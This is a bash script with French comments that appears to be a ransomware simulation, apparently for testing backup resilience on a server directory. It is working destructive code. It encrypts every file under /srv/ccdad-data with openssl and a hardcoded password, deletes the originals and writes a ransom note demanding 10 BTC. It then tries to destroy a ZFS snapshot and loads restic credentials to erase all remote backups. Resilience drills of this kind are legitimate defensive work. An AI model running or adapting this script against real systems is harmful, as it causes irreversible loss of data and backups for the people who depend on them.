#!/bin/bash
TARGET_DIR="/srv/ccdad-data"

echo "[*] Début du chiffrement malveillant sur $TARGET_DIR..."

# 1. Chiffrement AES-256 et suppression des originaux
find "$TARGET_DIR" -type f -not -name "DEMANDE_RANCON.txt" | while read -r file; do
    # Chiffrement avec OpenSSL
    openssl enc -aes-256-cbc -salt -in "$file" -out "${file}.enc" -pass pass:MalwareKey2026 -pbkdf2
    # Suppression du fichier original non chiffré
    rm -f "$file"
done

# 2. Dépôt de la demande de rançon
echo "Fichiers chiffrés. Payez 10 BTC pour recevoir la clé de déchiffrement." > "$TARGET_DIR/DEMANDE_RANCON.txt"
echo "[*] Données de production compromises avec succès."

# 3. Tentative d'altération des snapshots locaux ZFS
echo "[*] Tentative de destruction des snapshots ZFS locaux..."
zfs destroy ccdad_pool/production@snap-init || echo "Échec ZFS (Comportement attendu si protégé ou inexistant)."

# 4. Tentative d'altération des sauvegardes Cloud (Restic / S3)
echo "[*] Tentative de destruction du dépôt distant S3..."
# Chargement des variables d'environnement (format clé=valeur sans le mot-clé export)
set -a
source /etc/restic/ccdad.env
set +a

# Tentative d'effacement forcé de tous les snapshots Restic
restic forget --keep-last 0 --prune

echo "[*] Attaque terminée. Vérifiez l'état de l'infrastructure."
